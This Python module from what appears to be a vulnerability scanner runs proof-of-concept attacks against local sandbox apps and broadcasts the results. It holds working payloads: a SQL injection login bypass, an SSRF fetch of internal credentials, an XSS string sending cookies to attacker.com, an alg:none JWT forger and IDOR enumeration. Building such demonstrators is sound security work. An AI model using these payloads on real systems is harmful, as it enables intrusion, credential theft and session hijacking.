"""Isolated exploit demonstrator for sandbox environments.

After the scanner confirms a vulnerability, this module executes a
corresponding proof-of-concept against the matching local sandbox app
and streams the full HTTP request/response exchange to the dashboard.

This illustrates the practical consequences of each vulnerability type —
showing what a real attacker could accomplish with the confirmed flaw.

Each demonstration runs as a background asyncio task — any errors are
silently caught so they never interfere with the primary scan pipeline.
"""

import json
import time
import base64
import httpx
import os
from engine.realtime_publisher import broadcast_event

def _sandbox_host(service: str, default: str) -> str:
    return os.getenv(f"SANDBOX_HOST_{service.upper()}", default)

SANDBOX_URLS = {
    "Injection": f"http://{_sandbox_host('SQLI',  'sqli-sandbox')}:4001",
    "SSRF":      f"http://{_sandbox_host('SSRF',  'ssrf-sandbox')}:4002",
    "XSS":       f"http://{_sandbox_host('XSS',   'xss-sandbox')}:4003",
    "Auth":      f"http://{_sandbox_host('AUTH',  'auth-sandbox')}:4004",
    "IDOR":      f"http://{_sandbox_host('IDOR',  'idor-sandbox')}:4005",
}

_SSRF_INTERNAL = os.getenv("SSRF_INTERNAL_HOST", "ssrf-internal")


async def run_sandbox_demonstration(scan_id: str, vuln: dict, target_url: str):
    """Main dispatcher — routes to the appropriate sandbox exploit handler by vulnerability category."""
    category = vuln.get("category", "")
    dispatch = {
        "Injection": _demonstrate_sqli,
        "SSRF":      _demonstrate_ssrf,
        "XSS":       _demonstrate_xss,
        "Auth":      _demonstrate_auth,
        "IDOR":      _demonstrate_idor,
    }
    fn = dispatch.get(category)
    if not fn:
        return
    try:
        await fn(scan_id, vuln)
    except Exception as e:
        print(f"[sandbox-demo] {category} error: {e}", flush=True)


# === SQLi ===

async def _demonstrate_sqli(scan_id: str, vuln: dict):
    base_url = SANDBOX_URLS["Injection"]
    payload = "admin' OR '1'='1' --"

    await _thought(scan_id, f"Vulnerability identified — demonstrating SQL Injection impact on isolated sandbox...")

    async with httpx.AsyncClient(timeout=5) as client:
        try:
            await client.get(f"{base_url}/health")
        except Exception:
            await _thought(scan_id, "SQLi sandbox unreachable — skipping impact demo")
            return

        resp = await client.post(
            f"{base_url}/login",
            data={"username": payload, "password": "irrelevant"},
        )

    success = resp.status_code == 200 and "token" in resp.text

    await broadcast_event(scan_id, "exploit_attempt", {
        "vulnType": vuln.get("vulnType", "SQL Injection"),
        "endpoint": "/login",
        "method": "POST",
        "payload": f"username={payload}&password=irrelevant",
        "statusCode": resp.status_code,
        "response": _truncate(resp.text),
        "sandboxDemo": True,
    }, time.time() * 1000)

    if success:
        data = resp.json()
        await broadcast_event(scan_id, "vuln_confirmed", {
            "vulnType": "SQL Injection — Impact Demonstrated",
            "severity": "critical",
            "endpoint": "/login",
            "method": "POST",
            "payload": payload,
            "proof": f"Auth bypass succeeded on sandbox — JWT returned for role={data.get('role')}. No valid password used.",
            "cwe": "CWE-89",
            "sandboxDemo": True,
        }, time.time() * 1000)
        await _thought(scan_id, f"Impact confirmed: attacker can bypass authentication entirely — admin JWT obtained without credentials")


# === SSRF ===

async def _demonstrate_ssrf(scan_id: str, vuln: dict):
    base_url = SANDBOX_URLS["SSRF"]
    internal_target = f"http://{_SSRF_INTERNAL}:8080/credentials"

    await _thought(scan_id, f"Vulnerability identified — demonstrating SSRF impact on isolated sandbox...")

    async with httpx.AsyncClient(timeout=8) as client:
        try:
            await client.get(f"{base_url}/health")
        except Exception:
            await _thought(scan_id, "SSRF sandbox unreachable — skipping impact demo")
            return

        resp = await client.get(
            f"{base_url}/callback",
            params={"url": internal_target},
        )

    success = resp.status_code == 200 and ("aws_access_key_id" in resp.text or "credentials" in resp.text.lower())

    await broadcast_event(scan_id, "exploit_attempt", {
        "vulnType": vuln.get("vulnType", "SSRF"),
        "endpoint": "/callback",
        "method": "GET",
        "payload": f"url={internal_target}",
        "statusCode": resp.status_code,
        "response": _truncate(resp.text),
        "sandboxDemo": True,
    }, time.time() * 1000)

    if success:
        try:
            creds = resp.json()
            key_id = creds.get("aws_access_key_id", "")
            rds_pw = creds.get("rds_password", "")
            proof = f"Internal credentials exfiltrated via SSRF: aws_access_key_id={key_id}, rds_password={rds_pw}"
        except Exception:
            proof = f"Internal service response obtained: {resp.text[:200]}"

        await broadcast_event(scan_id, "vuln_confirmed", {
            "vulnType": "SSRF — Impact Demonstrated",
            "severity": "critical",
            "endpoint": "/callback",
            "method": "GET",
            "payload": f"url={internal_target}",
            "proof": proof,
            "cwe": "CWE-918",
            "sandboxDemo": True,
        }, time.time() * 1000)
        await _thought(scan_id, "Impact confirmed: attacker can reach internal services and exfiltrate cloud credentials, database passwords, and API keys")


# === XSS ===

async def _demonstrate_xss(scan_id: str, vuln: dict):
    base_url = SANDBOX_URLS["XSS"]
    payload = "<script>document.write('<img src=x onerror=fetch(`http://attacker.com/steal?c='+document.cookie+'`)>')</script>"

    await _thought(scan_id, f"Vulnerability identified — demonstrating XSS impact on isolated sandbox...")

    async with httpx.AsyncClient(timeout=5) as client:
        try:
            await client.get(f"{base_url}/health")
        except Exception:
            await _thought(scan_id, "XSS sandbox unreachable — skipping impact demo")
            return

        resp = await client.get(f"{base_url}/search", params={"q": payload})

    success = resp.status_code == 200 and "<script>" in resp.text

    await broadcast_event(scan_id, "exploit_attempt", {
        "vulnType": vuln.get("vulnType", "XSS"),
        "endpoint": "/search",
        "method": "GET",
        "payload": f"q={payload}",
        "statusCode": resp.status_code,
        "response": _truncate(resp.text),
        "sandboxDemo": True,
    }, time.time() * 1000)

    if success:
        await broadcast_event(scan_id, "vuln_confirmed", {
            "vulnType": "XSS — Impact Demonstrated",
            "severity": "high",
            "endpoint": "/search",
            "method": "GET",
            "payload": payload,
            "proof": "Script tag reflected unescaped — attacker can steal session cookies and execute arbitrary JavaScript in victim browsers.",
            "cwe": "CWE-79",
            "sandboxDemo": True,
        }, time.time() * 1000)
        await _thought(scan_id, "Impact confirmed: attacker can steal session tokens from any user who visits the page")


# === Auth Bypass ===

async def _demonstrate_auth(scan_id: str, vuln: dict):
    base_url = SANDBOX_URLS["Auth"]

    await _thought(scan_id, f"Vulnerability identified — demonstrating auth bypass impact on isolated sandbox...")

    async with httpx.AsyncClient(timeout=5) as client:
        try:
            await client.get(f"{base_url}/health")
        except Exception:
            await _thought(scan_id, "Auth sandbox unreachable — skipping impact demo")
            return

        forged_token = _forge_jwt_alg_none({"sub": "user", "role": "admin"})
        admin_resp = await client.get(
            f"{base_url}/admin",
            headers={"Authorization": f"Bearer {forged_token}"},
        )

    success = admin_resp.status_code == 200 and "Admin panel access granted" in admin_resp.text

    await broadcast_event(scan_id, "exploit_attempt", {
        "vulnType": vuln.get("vulnType", "Auth Bypass"),
        "endpoint": "/admin",
        "method": "GET",
        "payload": f"Authorization: Bearer {forged_token[:60]}...",
        "statusCode": admin_resp.status_code,
        "response": _truncate(admin_resp.text),
        "sandboxDemo": True,
    }, time.time() * 1000)

    if success:
        await broadcast_event(scan_id, "vuln_confirmed", {
            "vulnType": "Auth Bypass — Impact Demonstrated",
            "severity": "critical",
            "endpoint": "/admin",
            "method": "GET",
            "payload": "Forged JWT with alg:none, role=admin",
            "proof": "Admin panel accessed with unsigned forged token — attacker can impersonate any user including admins.",
            "cwe": "CWE-287",
            "sandboxDemo": True,
        }, time.time() * 1000)
        await _thought(scan_id, "Impact confirmed: attacker can forge admin tokens and access any privileged endpoint without credentials")


# === IDOR ===

async def _demonstrate_idor(scan_id: str, vuln: dict):
    base_url = SANDBOX_URLS["IDOR"]

    await _thought(scan_id, f"Vulnerability identified — demonstrating IDOR impact on isolated sandbox...")

    async with httpx.AsyncClient(timeout=5) as client:
        try:
            await client.get(f"{base_url}/health")
        except Exception:
            await _thought(scan_id, "IDOR sandbox unreachable — skipping impact demo")
            return

        responses = []
        for uid in range(1, 5):
            resp = await client.get(f"{base_url}/api/users/{uid}")
            if resp.status_code == 200:
                responses.append(resp.json())

    success = len(responses) > 1

    await broadcast_event(scan_id, "exploit_attempt", {
        "vulnType": vuln.get("vulnType", "IDOR"),
        "endpoint": "/api/users/{id}",
        "method": "GET",
        "payload": "GET /api/users/1, /api/users/2, /api/users/3, /api/users/4",
        "statusCode": 200 if success else 403,
        "response": _truncate(json.dumps(responses, indent=2)) if responses else "No data",
        "sandboxDemo": True,
    }, time.time() * 1000)

    if success:
        exposed = [f for f in ["ssn", "credit_card", "email"] if any(f in str(r) for r in responses)]
        await broadcast_event(scan_id, "vuln_confirmed", {
            "vulnType": "IDOR — Impact Demonstrated",
            "severity": "high",
            "endpoint": "/api/users/{id}",
            "method": "GET",
            "payload": "Sequential ID enumeration, no authentication",
            "proof": f"Accessed {len(responses)} user records without auth. Exposed PII: {', '.join(exposed)}",
            "cwe": "CWE-639",
            "sandboxDemo": True,
        }, time.time() * 1000)
        await _thought(scan_id, f"Impact confirmed: attacker can enumerate all user records and extract SSNs, credit cards, and emails")


# === Helpers ===

async def _thought(scan_id: str, text: str):
    await broadcast_event(scan_id, "agent_thought", {"thought": f"[Impact Demonstration] {text}"}, time.time() * 1000)


def _truncate(text: str, limit: int = 500) -> str:
    if len(text) <= limit:
        return text
    return text[:limit] + f"... [{len(text) - limit} chars truncated]"


def _b64url(data: str) -> str:
    return base64.urlsafe_b64encode(data.encode()).rstrip(b"=").decode()


def _forge_jwt_alg_none(payload: dict) -> str:
    header      = _b64url(json.dumps({"alg": "none", "typ": "JWT"}))
    payload_enc = _b64url(json.dumps(payload))
    return f"{header}.{payload_enc}."
